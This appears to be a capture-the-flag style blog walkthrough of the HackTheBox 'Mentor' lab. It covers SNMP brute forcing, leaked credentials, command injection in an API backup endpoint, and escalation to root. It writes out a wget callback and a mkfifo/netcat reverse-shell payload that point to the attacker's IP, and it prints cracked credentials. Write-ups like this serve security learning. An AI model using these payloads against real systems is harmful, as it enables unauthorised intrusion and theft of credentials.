---
title: "Hackthebox Mentor Walkthrough"
description: "Hackthebox Mentor Walkthrough"
date: 2026-12-05 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Mentor,Walkthrough,Linux]
image :
    path : /assets/img/mentor/banner.png
---

- Mentor is a Linux Medium Level Machine . it starts with a FastAPI application where i enumerate an api subdomain , then i brute force the SNMP community string to find a process argument that leaks james credentials . with the admin api i abuse a backup endpoint for command injection and land inside a container as svc , pull the postgres creds , reuse the box password for the svc ssh user and finally read the snmpd config to become james who can run /bin/sh as root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- i started with a simple nmap scan .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/mentor]
└─$ nmap -sC -sV -p- 10.129.228.102 --min-rate=5000 -oN mentor.nmap
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.52
|_http-title: Did not follow redirect to http://mentorquotes.htb/
Service Info: Host: mentorquotes.htb; OS: Linux
```

- so only ssh and http are open and the webserver redirects me to `mentorquotes.htb` so i added that to my hosts file .

![](/assets/img/mentor/20260103154723.png)

![](/assets/img/mentor/20260103154806.png)

![](/assets/img/mentor/20260103154812.png)

- the site is built on flask so there might be some kind of SSTI , i ran feroxbuster but it did not give me much .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/mentor]
└─$ feroxbuster --url http://mentorquotes.htb/
200      GET      167l      621w     5506c http://mentorquotes.htb/
403      GET        9l       28w      281c http://mentorquotes.htb/server-status
```

- i also did a udp scan and found snmp is open on 161 .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/mentor]
└─$ nmap -sU --min-rate=5000 10.129.228.102
PORT      STATE  SERVICE
161/udp   open   snmp
```

- snmp-check with the default community string gave me the basic system info .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/mentor]
└─$ snmp-check 10.129.228.102
  Host IP address               : 10.129.228.102
  Hostname                      : mentor
  Contact                       : Me <admin@mentorquotes.htb>
  Location                      : Sitting on the Dock of the Bay
```

- then i fuzzed for subdomains and found `api` .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/mentor]
└─$ wfuzz -c -w /usr/share/seclists/Discovery/DNS/bitquark-subdomains-top100000.txt -H 'Host:FUZZ.mentorquotes.htb' --hw=26 -u http://mentorquotes.htb
000000040:   404        0 L      2 W        22 Ch       "api"
```

![](/assets/img/mentor/20260103160306.png)

- i enumerated the api subdomain and found a FastAPI backend with swagger docs and an openapi.json .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/mentor]
└─$ feroxbuster --url http://api.mentorquotes.htb/
307      GET        0l        0w        0c http://api.mentorquotes.htb/admin => http://api.mentorquotes.htb/admin/
307      GET        0l        0w        0c http://api.mentorquotes.htb/users => http://api.mentorquotes.htb/users/
200      GET       31l       62w      969c http://api.mentorquotes.htb/docs
405      GET        1l        3w       31c http://api.mentorquotes.htb/admin/backup
405      GET        1l        3w       31c http://api.mentorquotes.htb/users/add
422      GET        1l        3w      186c http://api.mentorquotes.htb/admin/check
```

![](/assets/img/mentor/20260103160332.png)

![](/assets/img/mentor/20260103160403.png)

![](/assets/img/mentor/20260103160527.png)
![](/assets/img/mentor/20260103160540.png)

- the openapi.json exposed the whole schema and the contact name `james` . there is a signup and a login endpoint so i created my own account .

```
{
  "email": "nothing@mentorquotes.htb",
  "username": "nothing",
  "password": "Nothing9#"
}
```

![](/assets/img/mentor/20260103160901.png)

![](/assets/img/mentor/20260103160919.png)

![](/assets/img/mentor/20260103161037.png)

- logging in gave me a JWT token .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/mentor]
└─$ curl -X 'POST' 'http://api.mentorquotes.htb/auth/login' -H 'Content-Type: application/json' -d '{"email":"nothing@mentorquotes.htb","username":"nothing","password":"Nothing9#"}'
"eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VybmFtZSI6Im5vdGhpbmci...."
```

![](/assets/img/mentor/20260103161520.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- the default community string was limited so i brute forced it with snmpbrute and found `internal` .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/mentor]
└─$ python3 snmpbrute.py -t 10.129.228.102
10.129.228.102 : 161 	Version (v2c):	internal
```

- a bulk walk with the internal string dumped every running process and one of them leaked a password in the argument of `login.py` .

```
iso.3.6.1.2.1.25.4.2.1.5.2099 = STRING: "/usr/local/bin/login.py kj23sadkj123as0-d213"
```

- so i logged in as james using that password and got his token .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/mentor]
└─$ curl -X 'POST' 'http://api.mentorquotes.htb/auth/login' -H 'Content-Type: application/json' -d '{"email":"james@mentorquotes.htb","username":"james","password":"kj23sadkj123as0-d213"}'
"eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VybmFtZSI6ImphbWVzIiwiZW1haWwiOiJqYW1lc0BtZW50b3JxdW90ZXMuaHRiIn0...."
```

- with james token i could reach the admin endpoints . the `/admin/backup` one wanted a `path` parameter .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/mentor]
└─$ curl -X POST http://api.mentorquotes.htb/admin/backup -H 'Authorization: <james-token>' -H 'Content-Type: application/json' -d '{"path":"/etc/passwd"}'
{"INFO":"Done!"}
```

- that path is passed straight to the shell on the backend so i tested a command injection and it called back to my machine .

```
{"path":"/etc/passwd; wget 10.10.14.39/letdoit"}
```

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/mentor]
└─$ python3 -m http.server 80
10.129.228.102 - - [03/Jan/2026 06:18:32] "GET /letdoit/app_backkup.tar HTTP/1.1" 404 -
```

- so i turned it into a reverse shell payload through burp repeater .

![](/assets/img/mentor/20260103165237.png)

```
{"path":"test;rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 10.10.14.39 1234 >/tmp/f;"}
```

![](/assets/img/mentor/20260103165530.png)

![](/assets/img/mentor/20260103165523.png)

- and i landed inside a small alpine container as svc with the user flag .

```
/home/svc # cat user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- the container was running the app so i read the db config and found the postgres credentials .

```
/app/app # cat db.py
DATABASE_URL = os.getenv("DATABASE_URL", "postgresql://postgres:postgres@172.22.0.1/mentorquotes_db")
```

![](/assets/img/mentor/20260103165939.png)
![](/assets/img/mentor/20260103170159.png)

![](/assets/img/mentor/20260103170208.png)

- i connected to the postgres service on the host and dumped the users table .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/mentor]
└─$ psql -U postgres -p 5432 -h 127.0.0.1
mentorquotes_db=# select * from users;
 id |          email           |  username   |             password
----+--------------------------+-------------+----------------------------------
  1 | james@mentorquotes.htb   | james       | 7ccdcd8c05b59add9c198d492b36a503
  2 | svc@mentorquotes.htb     | service_acc | 53f22d0dfa10dce7e29cd31f4f953fd8
```

![](/assets/img/mentor/20260103170352.png)

- i cracked the svc hash and got the password for the ssh user on the box .

```
svc:123meunomeeivani
```

![](/assets/img/mentor/20260103172506.png)

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/mentor]
└─$ ssh svc@10.129.228.102
svc@mentor:~$ cat user.txt
```

- linpeas showed a writable path entry but the real way up was in the snmpd config , it had a createUser line with a password .

![](/assets/img/mentor/20260103173036.png)

```
svc@mentor:/etc/snmp$ cat snmpd.conf
createUser bootstrap MD5 SuperSecurePassword123__ DES
```

- i reused that password to switch to james and he was allowed to run /bin/sh as root .

```
svc@mentor:/etc/snmp$ su james
james@mentor:/etc/snmp$ sudo -l
User james may run the following commands on mentor:
    (ALL) /bin/sh
james@mentor:/etc/snmp$ sudo /bin/sh
# whoami
root
# cat /root/root.txt
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
